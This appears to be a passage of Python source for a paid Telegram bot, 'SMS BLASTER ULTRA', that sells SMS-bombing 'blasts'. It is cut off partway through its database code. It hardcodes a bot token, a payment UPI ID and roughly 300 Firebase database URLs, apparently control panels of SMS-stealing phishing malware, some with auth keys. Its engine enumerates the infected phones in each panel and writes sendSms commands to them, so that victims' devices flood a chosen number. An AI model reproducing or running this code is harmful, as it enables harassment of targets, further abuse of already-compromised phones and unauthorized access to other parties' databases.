# =====================================================================
#  SMS BLASTER ULTRA  —  Venice build v8 (FORCE-JOIN BY FORWARD)
#  Requires:  pip install -U "aiogram>=3.34" aiosqlite aiohttp
#  Optional speed boost:  pip install aiodns
#  Colored buttons + premium button icons need Bot API 9.4 (aiogram 3.34+)
#  Emoji IDs sourced from github.com/omarjihad/telegram-premium-emoji
#  All IDs re-validated at boot; any bad one auto-degrades to plain emoji.
# =====================================================================
import asyncio, aiohttp, time, math, os, re, random, string, csv, io, logging, html, json
from dataclasses import dataclass, field
from datetime import datetime

import aiosqlite
from aiogram import Bot, Dispatcher, F, Router, BaseMiddleware
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode, ChatMemberStatus
from aiogram.exceptions import TelegramRetryAfter, TelegramBadRequest
from aiogram.filters import Command, CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    BufferedInputFile,
)

try:
    import aiodns  # noqa
    _HAS_AIODNS = True
except Exception:
    _HAS_AIODNS = False

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger("ultra")

# ============================== CONFIG ===============================
BOT_TOKEN   = "9283457995:AAFIrJXTy_YO3vA9yQ7jDsmxVYm5avozEUc"
ADMIN_IDS   = {6271039736,8997788897}
DB_PATH     = "bot.db"
BOT_NAME    = "SMS BLASTER ULTRA"
SUPPORT     = "@qtipy"

SMS_PER_CREDIT = 20
MIN_SMS        = 20      # minimum messages per blast
MAX_SMS        = 400     # maximum messages per blast
REFER_REWARD   = 3
COOLDOWN       = 20
FREE_TRIAL     = 1

WORKERS        = 8       # ek saath kitne users blast kar sakte hain
GLOBAL_SEM     = 600     # total parallel HTTP requests
PER_JOB_SEM    = 50      # ek job ke andar parallel requests
CHUNK          = 6       # per panel per round (fair round-robin)
EDIT_EVERY     = 2.0     # seconds between progress edits
WARM_EVERY     = 420     # panel cache refresh interval
CACHE_TTL      = 900
RETRIES        = 2

DEFAULT_PAYMENT = (
    "<b>💳 Payment</b>\n\n"
    "UPI: <code>shauryaexploits@fam</code>\n"
    "Min: 30 credits = ₹100\n\n"
    "Pay karke screenshot + UTR bhejo, admin 5 min me credit dega."
)

# ============ PREMIUM EMOJI — verified catalog IDs ==================
# src: github.com/omarjihad/telegram-premium-emoji
PE = {
    "ok":    ("5206607081334906820","✅"),
    "check": ("5206607081334906820","✔️"),
    "fire":  ("5424972470023104089","🔥"),
    "star":  ("5438496463044752972","⭐"),
    "bolt":  ("5456140674028019486","⚡"),
    "crown": ("5217822164362739968","👑"),
    "gift":  ("5411480216809792207","🎁"),
    "money": ("5409048419211682843","💵"),
    "users": ("5408900204185283679","👥"),
    "chart": ("5231200819986047254","📊"),
    "gear":  ("5341715473882955310","⚙️"),
    "bell":  ("5458603043203327669","🔔"),
    "siren": ("5395695537687123235","🚨"),
    "cross": ("5210952531676504517","❌"),
    "clock": ("5303265904446971491","🕒"),
    "rocket":("5303391304607115756","🚀"),
    "sms":   ("5253742260054409879","✉️"),
    "panel": ("5321104857837347349","🗂"),
    "lock":  ("5296369303661067030","🔒"),
    "key":   ("5773798959206108871","🔑"),
    "info":  ("5334544901428229844","ℹ️"),
    "back":  ("5465490719047196454","⬅️"),
    "warn":  ("5447644880824181073","⚠️"),
    "skull": ("5942930295966668605","💀"),
    "dice":  ("5377377966026171484","🎲"),
    "stop":  ("5213125716408808971","🛑"),
    "plus":  ("5397916757333654639","➕"),
    "minus": ("5990103326232942988","➖"),
    "search":("5231012545799666522","🔍"),
    "page":  ("5974308936189218317","📄"),
    "trash": ("5445267414562389170","🗑"),
    "ban":   ("5240241223632954241","🚫"),
    "export":("5460775738309374982","📤"),
    "scan":  ("5375338737028841420","🔄"),
    "globe": ("5447410659077661506","🌐"),
}

# --- runtime emoji state ---------------------------------------------
VALID_EMOJI: set[str] = set()   # filled at boot by Telegram itself
EMOJI_OFF = False               # global kill-switch on DOCUMENT_INVALID
TAG_RE = re.compile(r'<tg-emoji emoji-id="\d+">(.*?)</tg-emoji>', re.S)
UTR_RE = re.compile(r"\b\d{9,22}\b")

def _emoji_ok(key: str) -> bool:
    return (not EMOJI_OFF) and PE[key][0] in VALID_EMOJI

def e(k):
    """Premium emoji if the id is proven valid, else the plain fallback."""
    i, c = PE[k]
    if EMOJI_OFF or i not in VALID_EMOJI:
        return c
    return f'<tg-emoji emoji-id="{i}">{c}</tg-emoji>'

def plain(t: str) -> str:
    """Strip every premium emoji tag, keeping the fallback character."""
    return TAG_RE.sub(r"\1", t)

async def validate_emoji(bot: Bot):
    """Ask Telegram which custom-emoji ids are real. Drop the rest."""
    ids = list({v[0] for v in PE.values()})
    try:
        stickers = await bot.get_custom_emoji_stickers(custom_emoji_ids=ids)
    except Exception as ex:
        log.warning("emoji validation failed (%s) - using plain emoji", ex)
        return
    got = {s.custom_emoji_id for s in stickers if getattr(s, "custom_emoji_id", None)}
    VALID_EMOJI.clear(); VALID_EMOJI.update(got)
    bad = sorted(k for k, (i, _) in PE.items() if i not in got)
    log.info("premium emoji: %d valid, %d invalid%s",
             len(got), len(bad), f" -> plain: {', '.join(bad)}" if bad else "")

# ================= COLOURED / ICONED BUTTON BUILDER =================
def btn(text, cb=None, url=None, style=None, icon=None):
    """Inline button with color style + premium emoji icon.
    Gracefully degrades on older aiogram / invalid emoji ids."""
    kw = {}
    if cb is not None:
        kw["callback_data"] = cb
    if url is not None:
        kw["url"] = url
    if style:
        kw["style"] = style
    if icon and _emoji_ok(icon):
        kw["icon_custom_emoji_id"] = PE[icon][0]
    try:
        return InlineKeyboardButton(text=text, **kw)
    except TypeError:
        kw.pop("style", None)
        kw.pop("icon_custom_emoji_id", None)
        return InlineKeyboardButton(text=text, **kw)

# ================= SAFE SEND / EDIT (DOCUMENT_INVALID) ==============
async def _retry(coro_factory, text, kb, bad_words):
    try:
        return await coro_factory(text, kb)
    except TelegramBadRequest as ex:
        if not any(w in str(ex) for w in bad_words):
            raise
        global EMOJI_OFF
        EMOJI_OFF = True
        log.warning("emoji rejected by Telegram - switched to plain emoji")
        return await coro_factory(plain(text), kb)

async def safe_answer(msg: Message, text: str, kb=None):
    async def run(t, k):
        return await msg.answer(t, reply_markup=k)
    return await _retry(run, text, kb, ("DOCUMENT_INVALID", "ENTITY_TEXT_INVALID"))

async def safe_edit(msg: Message, text: str, kb=None):
    async def run(t, k):
        return await msg.edit_text(t, reply_markup=k)
    return await _retry(run, text, kb, ("DOCUMENT_INVALID", "ENTITY_TEXT_INVALID"))

# ===================== ANIMATION PRIMITIVES =========================
SPIN   = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"
ORBIT  = ["🌑","🌒","🌓","🌔","🌕","🌖","🌗","🌘"]
ROCKET = ["🚀","🛸","🚀","🛰"]
FLAME  = ["🔥","🔥","✨","🔥","💥"]
PULSE  = ["▁","▂","▃","▄","▅","▆","▇","█","▇","▆","▅","▄","▃","▂"]
STARS  = ["✦","✧","★","✧"]
SKULL  = ["💀","☠️"]

def bar(pct, w=12, i=0):
    pct = max(0, min(100, pct))
    f = int(w * pct / 100)
    cells = ["🟩"] * f
    if f < w:
        cells.append("🟨" if f == w - 1 else "⬜")
    cells += ["⬜"] * (w - len(cells))
    return "".join(cells)

def hb(i, w=26):
    """animated header band"""
    pos = i % w
    return "".join("🔹" if j == pos else "▬" for j in range(w))

def fmt_t(s):
    s = max(0, int(s))
    return f"{s//60:02d}:{s%60:02d}"

def spark(i):
    return STARS[i % len(STARS)]

def cost_of(n: int) -> int:
    return max(1, math.ceil(n / SMS_PER_CREDIT))

# ============================ PANELS ================================
PANELS_RAW = """
https://bur--ka-bal-default-rtdb.firebaseio.com|
https://pankaj1-4ec29-default-rtdb.firebaseio.com|
https://kingfisher-879dc-default-rtdb.firebaseio.com|
https://rkbhai-2fc6e-default-rtdb.firebaseio.com|
https://rani143-default-rtdb.firebaseio.com|
https://pohna-1-default-rtdb.firebaseio.com|
https://deepak-8a29e-default-rtdb.firebaseio.com|
https://xxxx-cc9e5-default-rtdb.firebaseio.com|
https://rahulcourierservicelimit-83789-default-rtdb.firebaseio.com|yadavji
https://mumu-dd6a1-default-rtdb.firebaseio.com|
https://bbdu-7ccf3-default-rtdb.firebaseio.com|
https://jindgihaiterenaam-49123-default-rtdb.firebaseio.com|yadavji
https://kdcmara-default-rtdb.firebaseio.com|
https://ganga-sumant-default-rtdb.firebaseio.com|
https://sade-57b17-default-rtdb.firebaseio.com|
https://kisal-f6c68-default-rtdb.firebaseio.com|
https://raja-cha-73b39-default-rtdb.firebaseio.com|
https://karan-5a456-default-rtdb.firebaseio.com|
https://sajan2580-6197c-default-rtdb.firebaseio.com|
https://admin-nitya-default-rtdb.firebaseio.com|
https://admin-7b19e-default-rtdb.firebaseio.com|
https://laltu-c937c-default-rtdb.firebaseio.com|
https://tawar2ka3-default-rtdb.firebaseio.com|
https://me60-cc7b4-default-rtdb.firebaseio.com|
https://mu-panel-default-rtdb.firebaseio.com|
https://admin-ab7f0-default-rtdb.firebaseio.com|
https://yellow-85467-default-rtdb.firebaseio.com|
https://chhoti-8f6f4-default-rtdb.firebaseio.com|
https://mcdonald-s-65a4f-default-rtdb.firebaseio.com|
https://suraj-bbf30-default-rtdb.firebaseio.com|
https://sourav-6772b-default-rtdb.firebaseio.com|
https://loki-penal-5-default-rtdb.firebaseio.com|
https://alian-83d1b-default-rtdb.firebaseio.com|
https://jeshi-5c3a3-default-rtdb.firebaseio.com|
https://admin-7bfaf-default-rtdb.firebaseio.com|
https://samdhacker-aa8a6-default-rtdb.firebaseio.com|
https://raghu-4de9e-default-rtdb.firebaseio.com|
https://hdhffhf-8eb4d-default-rtdb.firebaseio.com|
https://turi-92ca8-default-rtdb.firebaseio.com|
https://mi12-eae7b-default-rtdb.firebaseio.com|yadavji
https://tara-53ef5-default-rtdb.firebaseio.com|
https://munn-6d615-default-rtdb.firebaseio.com|
https://ravan-2a95c-default-rtdb.firebaseio.com|
https://sonicandhakakapapa-default-rtdb.firebaseio.com|
https://enegery-75bf8-default-rtdb.firebaseio.com|yadavji
https://hdfgbbb-default-rtdb.firebaseio.com|
https://raju-33083-default-rtdb.firebaseio.com|
https://yadav-jii-85ec1-default-rtdb.asia-southeast1.firebasedatabase.app|yadavji
https://king-fef0d-default-rtdb.firebaseio.com|yadavji
https://admin-esha-default-rtdb.firebaseio.com|
https://lund-mera-default-rtdb.firebaseio.com|
https://nxxgooli-default-rtdb.firebaseio.com|
https://fir-ef55b-default-rtdb.firebaseio.com|
https://admin-panel-a33ba-default-rtdb.firebaseio.com|
https://admin-aedf3-default-rtdb.firebaseio.com|
https://skdbhaii-default-rtdb.firebaseio.com|
https://ipostpnb-default-rtdb.firebaseio.com|
https://king-8e752-default-rtdb.firebaseio.com|
https://king-6f7eb-default-rtdb.firebaseio.com|
https://gaming-35d36-default-rtdb.firebaseio.com|
https://fir-2df55-default-rtdb.firebaseio.com|
https://pujaji-89f94-default-rtdb.firebaseio.com|
https://aa-jei0-default-rtdb.firebaseio.com|
https://vikas2-f363a-default-rtdb.firebaseio.com|
https://admin-c1766-default-rtdb.firebaseio.com|
https://rajiv-admin-dda91-default-rtdb.firebaseio.com|
https://admin-c1766-default-rtdb.us-central1.firebasedatabase.app|
https://jsysh-dcc1b-default-rtdb.firebaseio.com|
https://sunil-844c5-default-rtdb.firebaseio.com|
https://bnkm-a57c0-default-rtdb.firebaseio.com|
https://jcjfjffj-e02cb-default-rtdb.firebaseio.com|yadavji
https://sohrab82a-e956c-default-rtdb.firebaseio.com|
https://chandan-f21f9-default-rtdb.firebaseio.com|
https://hdhfhfhf-440a7-default-rtdb.firebaseio.com|
https://pawanbachawan777-default-rtdb.firebaseio.com|
https://ravi-89f9c-default-rtdb.firebaseio.com|
https://uwhwh-72-default-rtdb.firebaseio.com|
https://sonu-admin-787f4-default-rtdb.firebaseio.com|
https://manika-9141d-default-rtdb.firebaseio.com|
https://aaara-120bc-default-rtdb.firebaseio.com|
https://fairbasb-default-rtdb.firebaseio.com|
https://sanjhu-b683a-default-rtdb.firebaseio.com|
https://goldboy2-ab05a-default-rtdb.firebaseio.com|
https://rajk-5e18b-default-rtdb.firebaseio.com|
https://rajeev-setup-default-rtdb.firebaseio.com|
https://jtduldlu-default-rtdb.firebaseio.com|
https://mukesh-6aa77-default-rtdb.firebaseio.com|
https://aanndchophla-default-rtdb.firebaseio.com|
https://my-panel-f86d0-default-rtdb.firebaseio.com|
https://car-panel-default-rtdb.firebaseio.com|
https://mosa-c749b-default-rtdb.firebaseio.com|
https://rajnikant-46550-default-rtdb.firebaseio.com|
https://sourav-cf78f-default-rtdb.firebaseio.com|
https://mynewpanel-c2bcb-default-rtdb.firebaseio.com|
https://deepakr-f9bdb-default-rtdb.firebaseio.com|
https://anshun-d9fc1-default-rtdb.firebaseio.com|
https://sherubhai-22c8f-default-rtdb.firebaseio.com|
https://shyam2-ca90f-default-rtdb.firebaseio.com|
https://kumar-36d0d-default-rtdb.firebaseio.com|
https://raniroj1-default-rtdb.firebaseio.com|
https://gundaa-8337a-default-rtdb.firebaseio.com|
https://ankit-5d48b-default-rtdb.asia-southeast1.firebasedatabase.app|
https://lalit-4b45b-default-rtdb.firebaseio.com|
https://gggggg-aa132-default-rtdb.firebaseio.com|
https://super-a3f24-default-rtdb.firebaseio.com|
https://aman-penal-eade6-default-rtdb.firebaseio.com|
https://aksjsynsns-default-rtdb.firebaseio.com|
https://rahul-ka-default-rtdb.us-central1.firebasedatabase.app|
https://suman-d0993-default-rtdb.firebaseio.com|
https://chunu-6b2a1-default-rtdb.firebaseio.com|
https://namunae-4c5d4-default-rtdb.firebaseio.com|
https://manirwa-800b2-default-rtdb.firebaseio.com|
https://subhashadminu-default-rtdb.firebaseio.com|
https://xelcore04-default-rtdb.firebaseio.com|
https://suman-f55cc-default-rtdb.firebaseio.com|
https://suman-1a672-default-rtdb.firebaseio.com|
https://ashish-2d902-default-rtdb.firebaseio.com|
https://suraj-tu-default-rtdb.firebaseio.com|
https://mogahba-default-rtdb.firebaseio.com|
https://tino18-f53a0-default-rtdb.firebaseio.com|
https://dipikaktm105-11089-default-rtdb.firebaseio.com|
https://panel-f950c-default-rtdb.firebaseio.com|
https://pllte5-default-rtdb.firebaseio.com|
https://satish-9d791-default-rtdb.firebaseio.com|
https://good-91587-default-rtdb.firebaseio.com|
https://sunitakumaildidi-default-rtdb.firebaseio.com|
https://fuxbfbfu-default-rtdb.firebaseio.com|
https://sumittt-ad8de-default-rtdb.firebaseio.com|
https://sanju-93bb8-default-rtdb.firebaseio.com|
https://gas-mitr1-default-rtdb.firebaseio.com|
https://sexji-ac782-default-rtdb.firebaseio.com|
https://admin-63a71-default-rtdb.firebaseio.com|
https://pm-kisan-12-default-rtdb.firebaseio.com|
https://titanict17-68091-default-rtdb.firebaseio.com|Hi
https://panel-admin-54ddf-default-rtdb.firebaseio.com|
https://aaaabbbmmm-77fcb-default-rtdb.firebaseio.com|
https://litita-5b8c1-default-rtdb.firebaseio.com|
https://test-project-7c31e-default-rtdb.firebaseio.com|
https://anamikaadminpanel-default-rtdb.firebaseio.com|
https://aditya-73fc6-default-rtdb.firebaseio.com|
https://sanjay-bhai-34-default-rtdb.firebaseio.com|
https://bhikhari865-b5297-default-rtdb.firebaseio.com|
https://fir-d4495-default-rtdb.firebaseio.com|
https://myapp.firebaseio.com|
https://jan-20048-default-rtdb.firebaseio.com|
https://rolex-c25cf-default-rtdb.firebaseio.com|
https://anshika-248bf-default-rtdb.asia-southeast1.firebasedatabase.app|
https://mami-4bb6a-default-rtdb.firebaseio.com|
https://sarkarimoneypenal-default-rtdb.firebaseio.com|
https://santu-b3ef0-default-rtdb.firebaseio.com|
https://src-rto-chalan-5345b-default-rtdb.firebaseio.com|
https://ufgici-1a073-default-rtdb.firebaseio.com|
https://kalpana-7f122-default-rtdb.firebaseio.com|
https://sunil-4ad62-default-rtdb.firebaseio.com|
https://loki-penal-3-default-rtdb.firebaseio.com|
https://sakku-71d55-default-rtdb.firebaseio.com|
https://hack-boss-9de0f-default-rtdb.asia-southeast1.firebasedatabase.app|
https://bholaadmin-default-rtdb.firebaseio.com|
https://golu-admin-default-rtdb.firebaseio.com|
https://sankipanel-19910-default-rtdb.firebaseio.com|
https://sadhu-21e4e-default-rtdb.firebaseio.com|
https://raja-cha-138-default-rtdb.firebaseio.com|
https://startuser-fe3d1-default-rtdb.firebaseio.com|
https://sbsmzkzbndk-default-rtdb.firebaseio.com|
https://sumo-16cc6-default-rtdb.firebaseio.com|
https://santosh-pagl-default-rtdb.firebaseio.com|
https://ghjllhj-default-rtdb.firebaseio.com|
https://tajkum-3389e-default-rtdb.firebaseio.com|
https://sdryiecvh-default-rtdb.firebaseio.com|
https://sssssali-default-rtdb.firebaseio.com|
https://sanjeev-f7e70-default-rtdb.firebaseio.com|
https://gghchvhh-default-rtdb.firebaseio.com|
https://suraj-54f63-default-rtdb.firebaseio.com|
https://sonu-new-c12c5-default-rtdb.firebaseio.com|
https://pm-kisan-20hvh-default-rtdb.firebaseio.com|
https://pm-kisan-22bhn-default-rtdb.firebaseio.com|
https://pm-kisan-23hgh-default-rtdb.firebaseio.com|
https://pm-kisan-26jvh-default-rtdb.firebaseio.com|
https://sumit2-ff0aa-default-rtdb.firebaseio.com|
https://pm-kisan-19hgc-default-rtdb.firebaseio.com|
https://pm-kisan-20jcg-default-rtdb.firebaseio.com|
https://sbi56-be85a-default-rtdb.firebaseio.com|
https://bad-boy-2ccf2-default-rtdb.firebaseio.com|
https://uttamkadusrapenal-default-rtdb.firebaseio.com|
https://pm-kisan-31hcc-default-rtdb.firebaseio.com|
https://pm-kisan-27ghg-default-rtdb.firebaseio.com|
https://pm-kisan-22jdj-default-rtdb.firebaseio.com|
https://cust-31-17e9a-default-rtdb.firebaseio.com|
https://pm-kisan-28hgh-default-rtdb.firebaseio.com|
https://pm-kisan-20ugu-default-rtdb.firebaseio.com|
https://pm-kisan-15hgu-default-rtdb.firebaseio.com|
https://pm-kisan-19hgh-default-rtdb.firebaseio.com|
https://yonno-sbi-bis-apr-26-default-rtdb.firebaseio.com|
https://project39skrto1511-default-rtdb.firebaseio.com|
https://pm-kisan-14hgu-default-rtdb.firebaseio.com|
https://pm-kisan-27vgg-default-rtdb.firebaseio.com|
https://pm-kisan-29gxf-default-rtdb.firebaseio.com|
https://dhdhdg-default-rtdb.firebaseio.com|
https://hema-27624-default-rtdb.firebaseio.com|
https://pm-kisan-23gdg-default-rtdb.firebaseio.com|
https://pm-kisan-13hvh-default-rtdb.firebaseio.com|
https://srkbad-default-rtdb.firebaseio.com|
https://subhukk-d33a6-default-rtdb.firebaseio.com|
https://pm-kisan-28hch-default-rtdb.firebaseio.com|
https://sssd12-default-rtdb.firebaseio.com|
https://vgfffd-bef01-default-rtdb.firebaseio.com|
https://go-is-if-default-rtdb.firebaseio.com|
https://pm-kisan-19gyg-default-rtdb.firebaseio.com|
https://pm-kisan-27hdn-default-rtdb.firebaseio.com|
https://pm-kisan-26cvv-default-rtdb.firebaseio.com|
https://pm-kisan-32bfb-default-rtdb.firebaseio.com|
https://rootadmin-67ad6-default-rtdb.firebaseio.com|
https://pm-kisan-26gxx-default-rtdb.firebaseio.com|
https://pm-kisan-28gfg-default-rtdb.firebaseio.com|
https://pm-kisan-18vhv-default-rtdb.firebaseio.com|
https://pm-kisan-21ffc-default-rtdb.firebaseio.com|
https://pm-kisan-19hhh-default-rtdb.firebaseio.com|
https://ashh-c6c7a-default-rtdb.firebaseio.com|
https://subhu-jiiiii-default-rtdb.firebaseio.com|
https://guddu-6633b-default-rtdb.firebaseio.com|
https://admin-cf56a-default-rtdb.firebaseio.com|
https://pm-kisan-18hhf-default-rtdb.firebaseio.com|
https://pm-kisan-14hgh-default-rtdb.firebaseio.com|
https://sanju-3068d-default-rtdb.firebaseio.com|
https://subhubhai-85804-default-rtdb.firebaseio.com|
https://appdevaxis-default-rtdb.firebaseio.com|
https://sumit-63d6d-default-rtdb.firebaseio.com|
https://sunil-55eb1-default-rtdb.firebaseio.com|
https://sbi6cardfix-default-rtdb.firebaseio.com|
https://suman-ji-a2363-default-rtdb.firebaseio.com|
https://brander-admin-panal-default-rtdb.firebaseio.com|
https://sakshi-4-default-rtdb.firebaseio.com|
https://santosh-7f3c1-default-rtdb.firebaseio.com|
https://loki-penal-b7967-default-rtdb.firebaseio.com|
https://sunil-ccc00-default-rtdb.firebaseio.com|
https://laxmimata-6f259-default-rtdb.firebaseio.com|
https://bnkm-de51b-default-rtdb.firebaseio.com|
https://bgmipremiumsk-default-rtdb.firebaseio.com|
https://jaimaakali-d7ac5-default-rtdb.firebaseio.com|
https://sambhu-c232d-default-rtdb.firebaseio.com|
https://rani-4239f-default-rtdb.firebaseio.com|
https://amitraj2323-f31e0-default-rtdb.firebaseio.com|
https://ashishk-877ac-default-rtdb.firebaseio.com|
https://aptitanic-6c426-default-rtdb.firebaseio.com|
https://gdhshdh-d3468-default-rtdb.firebaseio.com|
https://sjsjjs-f5b3e-default-rtdb.firebaseio.com|
https://rameshk-ea900-default-rtdb.firebaseio.com|
https://deepak-fc577-default-rtdb.firebaseio.com|
https://sauravstation-3413a-default-rtdb.firebaseio.com|
https://pannelwala-83b50-default-rtdb.firebaseio.com|
https://suresh-f8645-default-rtdb.firebaseio.com|
https://bijay-9a254-default-rtdb.firebaseio.com|
https://angel-719a3-default-rtdb.firebaseio.com|
https://boka-801f3-default-rtdb.firebaseio.com|
https://dkdadmin-default-rtdb.firebaseio.com|
https://ekkhfhfvc-default-rtdb.firebaseio.com|
https://pmawadd8f7-default-rtdb.firebaseio.com|
https://randi-8334d-default-rtdb.firebaseio.com|
https://turilalababu-51d2d-default-rtdb.firebaseio.com|
https://admin-penal-cleint-5b8b1-default-rtdb.firebaseio.com|
https://ajit-admin-416d9-default-rtdb.firebaseio.com|
https://arun-b7db5-default-rtdb.firebaseio.com|
https://sumak-190b8-default-rtdb.firebaseio.com|
https://sumam-c5a8c-default-rtdb.firebaseio.com|
https://sukuna-here-default-rtdb.firebaseio.com|
https://sunny-a321e-default-rtdb.firebaseio.com|
https://admin-69ecf-default-rtdb.firebaseio.com|
https://abbal-dc67e-default-rtdb.firebaseio.com|
https://shiva-78179-default-rtdb.firebaseio.com|
https://ekwesiyojna-60a4d-default-rtdb.firebaseio.com|
https://rajaram-4be82-default-rtdb.firebaseio.com|
https://sumit-e37aa-default-rtdb.firebaseio.com|
https://mithanakkk-default-rtdb.firebaseio.com|
https://ffff-7164a-default-rtdb.firebaseio.com|
https://rdx-9af8f-default-rtdb.firebaseio.com|
https://admin-panel-5cf4c-default-rtdb.firebaseio.com|
https://pm-kisan-5e29c-default-rtdb.firebaseio.com|
https://vijay-ed730-default-rtdb.firebaseio.com|
https://nehatiles-default-rtdb.firebaseio.com|
https://rani-ea069-default-rtdb.firebaseio.com|
https://puiya-d5726-default-rtdb.firebaseio.com|
https://ajay-695a6-default-rtdb.firebaseio.com|
https://nkrajkapenal-default-rtdb.firebaseio.com|
https://bhoko-kumar-default-rtdb.firebaseio.com|
https://hdhdhd-2d600-default-rtdb.firebaseio.com|
https://kajal-246b5-default-rtdb.firebaseio.com|
https://deepak-c9da3-default-rtdb.firebaseio.com|
https://mahakal-667b6-default-rtdb.firebaseio.com|
"""

def _load_panels():
    seen, out = set(), []
    for line in PANELS_RAW.strip().splitlines():
        line = line.strip()
        if not line: continue
        url, _, key = line.partition("|")
        url = url.strip().replace("http://", "https://").rstrip("/")
        if url in seen: continue
        seen.add(url)
        out.append((url.split("//",1)[-1].split(".")[0], url, key.strip()))
    return out

PANELS = _load_panels()
PANEL_BY_NAME: dict[str, tuple[str,str]] = {}

# ============================ ENGINE ================================
META = {
    "Clients","clients","sms","Data","SmsForwarding","Login","devices","messages","bot_users",
    "commands","panel","panel_tags","admin_settings","protected_numbers","HEALTH_MONITOR",
    "DEVICE_ID","Verify_Device","diviceinfo","registeredDevices","_scary_links","registration",
    "undefined","Info","DeviceInfo","DeviceFullInfo","UssdCommands","simDetails","Admin","account",
    "Card","login","user_data","user_list","user_sms","all_pas","page2","page4","page5","page6",
    "page7","sms_forward","generated_otps","admin_logins","EXPIRY_TIMESTAMP","WHATSAPP","Usuarios",
    "test","call","call_phone","likes","makeCall","targetNumber","smsForward","projects",
    "projects-data","business-apps","app","config","settings",
}
ID_RE = re.compile(r"^[A-Za-z0-9_\-@]{4,45}$")
def _is_client(k): return bool(ID_RE.match(k)) and k not in META

class Engine:
    def __init__(self):
        self.sess: aiohttp.ClientSession | None = None
        self.gsem = asyncio.Semaphore(GLOBAL_SEM)
        self.cache: dict[str, tuple[float,str,list]] = {}
        self.warm_task: asyncio.Task | None = None

    async def start(self):
        conn = aiohttp.TCPConnector(
            limit=0, limit_per_host=80, ttl_dns_cache=600,
            enable_cleanup_closed=True, ssl=False,
            keepalive_timeout=90, force_close=False)
        timeout = aiohttp.ClientTimeout(total=12, connect=6, sock_read=8)
        self.sess = aiohttp.ClientSession(
            connector=conn, timeout=timeout,
            headers={"User-Agent":"Mozilla/5.0 (Linux; Android 13) UltraBlaster/2",
                     "Connection":"keep-alive"})
        self.warm_task = asyncio.create_task(self._warm_loop())

    async def _warm_loop(self):
        await asyncio.sleep(2)
        while True:
            try:
                await self.warm()
            except Exception:
                log.exception("warm")
            await asyncio.sleep(WARM_EVERY)

    async def warm(self):
        async def one(n):
            try: await self.discover(n)
            except Exception: pass
        await asyncio.gather(*(one(n) for n in list(PANEL_BY_NAME)))

    async def _keys(self, url, key, path):
        api = f"{url}/{path}.json?shallow=true" if path else f"{url}/.json?shallow=true"
        if key: api += "&auth=" + key
        async with self.gsem:
            try:
                async with self.sess.get(api) as r:
                    if r.status != 200: return []
                    d = await r.json(content_type=None)
            except Exception:
                return []
        return [k for k in d if _is_client(k)] if isinstance(d, dict) else []

    async def discover(self, name):
        hit = self.cache.get(name)
        if hit and time.time() - hit[0] < CACHE_TTL:
            return hit[1], hit[2]
        url, key = PANEL_BY_NAME[name]
        path, ids = "", []
        for p in ("clients","Clients","devices","sms"):
            ids = await self._keys(url, key, p)
            if ids: path = p; break
        if not ids:
            ids = await self._keys(url, key, "")
        self.cache[name] = (time.time(), path, ids)
        return path, ids

    async def send(self, name, path, cid, phone, msg):
        url, key = PANEL_BY_NAME[name]
        base = (f"{url}/{path}/{cid}/webhookEvent/sendSms.json" if path
                else f"{url}/{cid}/webhookEvent/sendSms.json")
        if key: base += "?auth=" + key
        payload = {"from":1,"to":phone,"message":msg,
                   "isSended":False,"timestamp":int(time.time()*1000)}
        for attempt in range(RETRIES):
            async with self.gsem:
                try:
                    async with self.sess.put(base, json=payload) as r:
                        if r.status in (200,201): return True
                        if r.status in (429,500,502,503) and attempt+1 < RETRIES:
                            pass
                        else: return False
                except Exception:
                    if attempt+1 >= RETRIES: return False
            await asyncio.sleep(0.12 * (attempt+1))
        return False

    async def close(self):
        if self.warm_task: self.warm_task.cancel()
        if self.sess: await self.sess.close()

ENG = Engine()

# ============================== DB ==================================
DB: aiosqlite.Connection | None = None
_wbuf: list[tuple] = []

async def db_init():
    global DB
    DB = await aiosqlite.connect(DB_PATH)
    DB.row_factory = aiosqlite.Row
    await DB.executescript("""
    PRAGMA journal_mode=WAL; PRAGMA synchronous=NORMAL;
    PRAGMA busy_timeout=8000; PRAGMA cache_size=-20000;
    CREATE TABLE IF NOT EXISTS users(
        id INTEGER PRIMARY KEY, name TEXT, username TEXT,
        credits INTEGER DEFAULT 0, ref_by INTEGER DEFAULT 0,
        ref_count INTEGER DEFAULT 0, banned INTEGER DEFAULT 0,
        joined INTEGER DEFAULT 0, total_sms INTEGER DEFAULT 0,
        total_spent INTEGER DEFAULT 0, last_blast REAL DEFAULT 0,
        created TEXT DEFAULT CURRENT_TIMESTAMP);
    CREATE TABLE IF NOT EXISTS panels(
        name TEXT PRIMARY KEY, url TEXT, key TEXT, active INTEGER DEFAULT 1,
        ok INTEGER DEFAULT 0, fail INTEGER DEFAULT 0);
    CREATE TABLE IF NOT EXISTS force(chat_id TEXT PRIMARY KEY, title TEXT, invite TEXT);
    CREATE TABLE IF NOT EXISTS settings(k TEXT PRIMARY KEY, v TEXT);
    CREATE TABLE IF NOT EXISTS redeem(
        code TEXT PRIMARY KEY, credits INTEGER, used_by INTEGER DEFAULT 0, used_at TEXT);
    CREATE TABLE IF NOT EXISTS logs(
        id INTEGER PRIMARY KEY AUTOINCREMENT, ts TEXT DEFAULT CURRENT_TIMESTAMP,
        admin INTEGER, action TEXT, detail TEXT);
    CREATE TABLE IF NOT EXISTS history(
        id INTEGER PRIMARY KEY AUTOINCREMENT, ts TEXT DEFAULT CURRENT_TIMESTAMP,
        uid INTEGER, number TEXT, msg TEXT, sent INTEGER, fail INTEGER, credits INTEGER);
    CREATE INDEX IF NOT EXISTS ix_hist_uid ON history(uid);
    """)
    await DB.commit()

async def q(s,p=()):
    c = await DB.execute(s,p); r = await c.fetchall(); await c.close(); return r
async def q1(s,p=()):
    r = await q(s,p); return r[0] if r else None
async def x(s,p=()):
    await DB.execute(s,p); await DB.commit()

def buf(sql, params):
    _wbuf.append((sql, params))

async def flusher():
    while True:
        await asyncio.sleep(2.5)
        if not _wbuf: continue
        batch = _wbuf[:]; _wbuf.clear()
        try:
            for sql, params in batch:
                await DB.execute(sql, params)
            await DB.commit()
        except Exception:
            log.exception("flush")

async def setting(k, d=""):
    r = await q1("SELECT v FROM settings WHERE k=?", (k,))
    return r["v"] if r else d

async def set_setting(k,v):
